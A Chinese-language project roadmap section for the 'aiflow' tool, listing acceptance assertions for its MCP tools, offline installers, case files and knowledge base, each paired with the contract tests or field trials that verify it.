### W6：可选扩展

| # | 断言 | 验收 |
|---|---|---|
| W-6.1 | `aiflow diff <dev-bundle> <field-bundle>` 检测 versions / profile / evidence 差异并给 next_actions | ✅ `tests/contract/test_env_diff.py` |
| W-6.2 | 相同 bundle → identical；缺 bundle → failure + next_actions；diff 只读；CLI `--json` 可用 | ✅ `tests/contract/test_env_diff.py` |
| W-6.3 | `Profile.company` 解析；`workspace_dir` 使用 company.data_root；相对 root 按 profile 目录解析 | ✅ `tests/unit/test_profile_company.py` |
| W-6.4 | ledger/collect 写 per-company root；company purge 只删 `<data-root>/workspaces`（默认 dry-run，危险路径拒绝）；CLI show/purge | ✅ `tests/contract/test_company_isolation.py` |
| W-6.5 | PlatformIO：`pio run` 构建 / `pio run -t upload` 烧写；只认 `SUCCESS` 标记；policy ask/deny 阻断；`init` 把 `mcu-platformio` 映射到 `platformio` | ✅ `tests/unit/test_build_platformio.py`（7）、`test_deploy_platformio.py`（9）、`tests/contract/test_w6_2_adapters.py`（6） |
| W-6.6 | OpenOCD / ST-Link 烧写：argv/命令正确；`Verified OK`/校验标记 fail-closed；`.bin`/stlink 必须 `base_address`；policy 阻断；CLI 推断失败显式报错 | ✅ `tests/unit/test_deploy_openocd.py`（10）、`test_deploy_stlink.py`（10）；真机验证留后续 |
| W-6.7 | `case save` 只写 `<workspace_dir>/cases/<id>.md`（项目目录零写入）；frontmatter 可机读；正文由 `skills/case_file/template.md` 填充；自由文本脱敏；原子写无残留；`--title`/`--symptom` 必填；模板缺失显式失败；CLI 可用 | ✅ `tests/contract/test_case_save.py`（6 条） |
| W-6.8 | `case list` 按 created_at 倒序、支持 limit、坏文件进 warnings；`case show` 返回原文+metadata、拒绝路径穿越、缺失给 next_actions；list/show 只读；CLI `--json` 可用 | ✅ `tests/contract/test_case_list_show.py`（7 条） |
| W-6.9 | `case search` 大小写不敏感匹配标题/症状/正文/标签；按命中次数倒序、limit 生效；空 query 失败、无命中空列表、坏文件 warnings；只读；CLI 可用 | ✅ `tests/contract/test_case_search.py`（6 条） |

---

### Stage B：泛化首个切片（2026-11-20）

| # | 断言 | 验收 |
|---|---|---|
| SB-1 | 从未接过的 `Check_Rk/TestTool` 只加工具侧 profile（+ `ssh_run` policy），完成 host build、target build、SSH deploy、target 运行 | ✅ host/target 0 错误；`service_active=true`；`wmctrl -l` 见窗口“产线测试工具”；无核心代码改动 |
| SB-2 | 踩坑沉淀为 case 并可检索 | ✅ `case-20261120T081608298950Z`（SSH 挂住 + 缺字体）；`case search systemd-run` 命中 |

### Stage B：第 2 个切片（2026-11-21，Windows Python）

| # | 断言 | 验收 |
|---|---|---|
| SB-3 | 与 `wirelessLed_sim3` 同源的上位机 `upper_pc_sim3`（PyQt5）拷到工具侧测试区，只加 profile 完成 `brief → doctor → run --host` | ✅ `brief` 三栏 + fallback；`doctor` 仅 `deploy.host` missing（Python 上位机不部署）；`run --host` 后台 PID 存活、窗口标题“车间无线 LED 寻料配置工具”，随后终止 |
| SB-4 | 运行时不改用户项目、不装依赖 | ✅ 源码拷贝到 `E:\aiflow\test\wirelessLed_sim3\tools\upper_pc_sim3`（桌面原件未动）；使用系统 Python 3.14（已装 PyQt5），未 `pip install` |
| SB-5 | 暴露的契约不一致必须报告、不擅自修 | ⚠️ `build.adapter: ""` 被 loader 默认成 `cmake` → `doctor` 误报可 build；`aiflow build` 实为 `no build steps or command`（**已由 G7 修复**，T-5.42） |

### Stage B：第 3 切片（2026-11-21，Windows IAR/C）

| # | 断言 | 验收 |
|---|---|---|
| SB-6 | 从未接过的 IAR 工程 `D86`（LPC17xx，C）只加工具侧 profile，完成 `brief → doctor → build` | ✅ brief 识别 `mcu-iar` + entry；doctor `Missing: (none)`；IAR 7.3 `-build Flash` → exit 0、Errors: 0、Warnings: 690，产物 `D86-firmware_V009c.bin` |
| SB-7 | 用户工程零写入；依赖目录按相对层级拷贝 | ✅ 只拷 `V009/` + 上级 `lib/`、`Font/` 到 `E:\aiflow\test\D86\`；原件未动；首轮 88 errors 证明漏拷会失败 |
| SB-8 | 新发现同类契约不一致必须记录 | ✅ 发现 `deploy` 段缺省时 loader 默认 `adapter: ssh`（RESUME 0.7），**已由 G8 修复**（T-5.43） |

---

### Stage C：产品化（C1-C4 已实现，C5-C6 待实现）

| # | 断言 | 状态 |
|---|---|---|
| C-1 | 第一个对话：onboarding skill 检测 OS/Python/离线包，给安装/RAG/MCP/API 选项，执行后明确提示重启；用户不手敲命令 | ✅ `cc_skills/onboarding|usage|router` + 基础角色已落；`tests/contract/test_cc_skills_layout.py`（11 条）；安装器 C2 已可用；C3 离线包已可支撑端到端演练（真实新公司演练待做） |
| C-2 | 第二个对话：MCP 按 cwd 自动解析 profile；无 profile 时 CC 执行 `aiflow init` 后继续；公司项目零写入 | ✅ `tests/unit/test_profile_resolve_cwd.py`（7 条：精确/父目录/嵌套/索引修复/零写入）、`tests/contract/test_mcp_auto_profile.py`（21 条）、`tests/contract/test_setup_cc_skills.py`（16 条：安装/卸载/dry-run/force/权限） |
| C-3 | 便携分发：本体包 + Win/Linux 配件包（core/RAG）离线安装；不碰系统 pip/配置；uninstall 可移除 MCP 条目；断网验收 | ✅ Linux core/wheels 实测 `--no-index` → 10 tools；Windows core+wheels 2026-11-24 PASS、RAG 2026-11-25 PASS @ 407000a；RAG 双平台已产；见 `PORTABLE_DISTRIBUTION.md` §9/§10 |
| C-3.1 | 本体包含 VERSION/BUNDLE.json/SHA256SUMS；排除 data/.venv/dist/wheels 内容/__pycache__/egg-info；脏工作区默认拒绝 | ✅ `tests/contract/test_bundle_core.py`（4 条）；`tests/contract/test_bundle_meta.py`（5 条） |
| C-3.2 | wheels 包平台参数正确（linux 无 --platform；windows win_amd64/pyver/cp/only-binary）；`--from-dir` 可打包；BUNDLE.json/MANIFEST/SHA256SUMS 齐全；旧 pack 脚本委托新脚本 | ✅ `tests/contract/test_bundle_wheels.py`（11 条） |
| C-3.3 | `install.sh --offline` 只用 `--no-index --find-links wheels`；PIP_CACHE_DIR 在工具目录内；平台不匹配失败、`--skip-bundle-check` 可显式跳过；`install.ps1` 声明 `-Offline` | ✅ `tests/contract/test_install_offline.py`（8 条） |
| C-3.4 | uninstall 默认 dry-run；只删 aiflow MCP/skills；工具目录守卫（/、$HOME、相对路径、非 aiflow 目录）；pip.conf mtime 不变；幂等 | ✅ `tests/contract/test_uninstall.py`（9 条） |
| C-3.5 | `aiflow setup --uninstall-mcp` 只删 aiflow 条目、保留其他配置、原子写/权限保留、坏 JSON 不动、dry-run 不写、与 install 互斥 | ✅ `tests/contract/test_setup_uninstall_mcp.py`（9 条） |
| C-3.6 | Linux 真实打包 + 临时 venv `--no-index` 安装 + `serve --check` = 10 tools；sidecar SHA256 可校验 | ✅ 2026-11-24 实测：core 约 0.7MB；wheels 43 个/17MB；`aiflow 0.1.0` + 10 tools |
| C-3.7 | Windows 真机：`install.ps1 -Offline` / `bundle_*.ps1` / `uninstall.ps1` / `accept_windows.ps1` | ✅ 2026-11-24 core+wheels `RESULT: PASS` @ e6c8657；2026-11-25 RAG `RESULT: PASS` @ 407000a（pytest 1261 + 19 skipped；`torch 2.14.1+cpu`；`embedding_dim 1024`）；离线安装 → 10 tools；uninstall 隔离 profile；真实 `~/.claude.json` 哈希未变；`tests/contract/test_windows_acceptance.py`（4 条） |
| C-3.8 | RAG 配件包：独立 `-rag` / `-rag-cpu` 命名（不覆盖 core）；模型复制到 `data/models/bge-m3`；`--cpu-torch` 不拉 nvidia/triton | ✅ Linux CPU 1.8G + Windows RAG CPU 1.7G 均已实产并验证（10 tools；`torch 2.14.1+cpu`；无 nvidia；embed 1024 维 norm=1.0；Windows PASS @ 407000a） |
| C-3.9 | 一键产包 `make_bundle.sh` / `.ps1`：core + 当前平台 wheels + RAG CPU（有模型时）+ `SHA256SUMS` / `DEPLOY.txt`；自动优先 pigz；DEPLOY 只写当前平台 | ✅ `tests/contract/test_make_bundle.py`（3 条）+ bundle 脚本 pigz 静态断言；Linux 实产见 `dist/` |
| C-3.10 | Windows >2GB 归档：`Compress-Archive` 2GB 限制由 `scripts/zip_util.ps1`（`tar.exe`/Zip64）解决；`accept_windows.ps1` PS 5.1 switch/引号修复；`make_bundle.ps1` / `bundle_wheels.ps1` 引号与 splatting 修复；Linux-only wheels 测试补 `LINUX_ONLY` | ✅ Windows RAG PASS @ 407000a；`make_bundle.ps1 -NoRag` / 带 RAG 实测；pytest 1261 + 19 skipped；Linux `.sh`/源码未改 |
| C-4 | 项目知识库：knowledge/references/sessions 写入工具侧、可脱敏、可 purge；`brief` 聚合 read_first；项目目录不变 | ✅ `tests/contract/test_knowledge.py`（7）、`test_reference.py`（6）、`test_brief_knowledge.py`（2）；共 15 条 |
| C-4.1 | knowledge add（architecture/decision/glossary 追加章节、session 独立文件）；redact；原子写；项目零写入 | ✅ `test_knowledge.py` |
| C-4.2 | knowledge list/search 只读；CLI `--json` | ✅ `test_knowledge.py` |
| C-4.3 | reference add 默认只记路径，`--copy` 才复制；index.json 原子写；重复登记幂等 | ✅ `test_reference.py` |
| C-4.4 | reference index 只刷新元数据（大小/哈希/缺失/PDF 标记），不建 RAG | ✅ `test_reference.py` |
| C-4.5 | brief 聚合 knowledge/references/cases/sessions + read_first；无 profile fallback 不强制 knowledge | ✅ `test_brief_knowledge.py` |
| C-4.6 | company purge 覆盖 workspace 内的 knowledge/references/cases；默认 dry-run | ✅ `test_knowledge.py::test_company_purge_removes_knowledge` |
| C-5 | CC 角色/路由：architect/developer/manager/qa/product skill；按意图选角色与工具；无匹配回退；不是多 Agent | 🚧 基础三角色（architect/developer/qa）+ router 已落（C1）；manager/product 与评估集待 C5 |
| C-6 | datasheet/RAG：真实 PDF 索引/检索；扫描版 OCR 未做时明确标注；RAG 离线包可安装 | ⬜ 待做 |

**验收原则**：Stage C 的每条必须有可执行验收；没有测试/演练的“设计完成”不算完成。

---

### W5：证据/Token

| # | 断言 | 验收 |
|---|---|---|
| W-5.1 | `aiflow serve --check` 工具数 ≤ 10 | ✅ `tests/contract/test_mcp_surface.py`；实际 10 |
| W-5.2 | 默认 MCP 工具不调用内部 DS；`workflow(action="start")` 默认 evidence，autonomous 需 `mode="autonomous"` | ✅ `tests/contract/test_evidence_mode.py` |
| W-5.3 | session ledger 记录输出字节/内部 LLM token/重试次数 | ✅ `tests/contract/test_session_ledger.py`；`aiflow ledger --json` |
| W-5.4 | D8013 autonomous 回放基线（tool calls / output bytes / LLM tokens / retries）与 W5-2 只读 evidence 基线对比；W1 历史基线缺失不伪造 | ✅ 2026-11-20：gate-reaching run 10,113 tokens / +1 MCP call / +334B / 0 retries / 998-char patch（analyze 6,719 + propose 3,394；retrieved 10 / located 5）；只读基线 4 calls / 14,478B / 0 tokens；run#1 failed 7,488 tokens（无索引）。caveat：MCP server 为旧进程，live gdb/journalctl 仍被触发；gdb 抓到 bash PID 已由 T-5.36 修复。S4 端到端（CLI 新进程，2026-11-20）：6,361 tokens / evidence sources=[] / retrieved 10 / propose 3,055 / review gate |
| W-5.5 | MCP 恰好 10 个高层工具；旧平铺工具不再暴露；低层能力在 CLI 有入口 | ✅ `tests/contract/test_mcp_surface.py`、`tests/unit/test_mcp_server.py` |
| W-5.6 | `collect` 只写工具侧 bundle，含 summary/journal/dmesg/versions/profile_summary 与 evidence_id | ✅ `tests/contract/test_collect_bundle.py` |
| W-5.7 | ledger 只写工具侧 workspace，不写项目目录；本机 DB token 累加自动落 ledger | ✅ `tests/contract/test_session_ledger.py` |
| W-5.8 | `daemon_loop` 连续失败记录日志并在 `max_failures` 后停止；成功清零计数 | ✅ `tests/unit/test_daemon_resilience.py`（P1-11） |
| W-5.9 | JLink 自动执行失败/输出含 Error 时，降级人工 gate 前写入 `warnings` | ✅ `tests/unit/test_user_execute_script_warnings.py`（P1-19） |
| W-5.10 | `init` 生成的 `profile.md` 不含 `.aiflow/` 指引；profile 落工具侧 | ✅ `tests/contract/test_no_trace_init_guidance.py` |

---

## 10. 文档契约

- `README.md` §7 必须列出核心文档：WHAT_IT_IS / ARCHITECTURE / CONVERSATION_RULES / README / CLAUDE / ROUTE / PRODUCT_MODEL；按任务文档 PROFILES / WORKFLOWS / EVIDENCE_AND_RAG / PLAYBOOK / PORTABLE / FUTURE_BACKLOG。
- `CLAUDE.md` 接手读法必须包含 PLAYBOOK + ROUTE；用户首次使用指向 PLAYBOOK。
- `CONVERSATION_RULES.md` §八 R37-R43 必须存在。
- `RESUME.md` 当前任务必须指向 `docs/ROUTE.md` 的 W/Stage 编号。
- `ARCHITECTURE.md` §1/§7/§8 必须指向新运行模型/数据流/路线；§8 P 表已归档，不得回流。
- `docs/archive/AUDIT.md` 顶部必须标注"历史审计，不是当前路线"。
- 任何文档不得把旧 P0/P1/P2 写成"当前主线"。
- `cc_skills/manifest.yaml` 必须覆盖所有 `cc_skills/**/SKILL.md`；`install_name` 唯一且带 `aiflow-` 前缀；C5 前角色只含 architect/developer/qa；技能正文不得写死公司/芯片/IP。
- MCP 执行类工具（build/run/deploy/debug/logs/collect）省略 `profile` 时必须按 cwd 解析或返回带 `next_actions` 的清晰失败；`brief/doctor/serial` 必须保留 fallback；显式 `profile` 永远优先。
- `aiflow setup` 默认只写 `~/.claude.json` 的 aiflow 条目；`--install-cc-skills` 才写 `~/.claude/skills/`；`--dry-run` 零写入；卸载只删 manifest 记录且未修改的技能。

---

_最后更新：2026-11-24｜C-1/C-2 落地（技能层 11 条 + C2 44 条契约测试）；Stage C 验收 C-1~C-6；文档契约改为 PLAYBOOK/PRODUCT_MODEL/FUTURE_BACKLOG；旧 T-1~T-6 保留。_
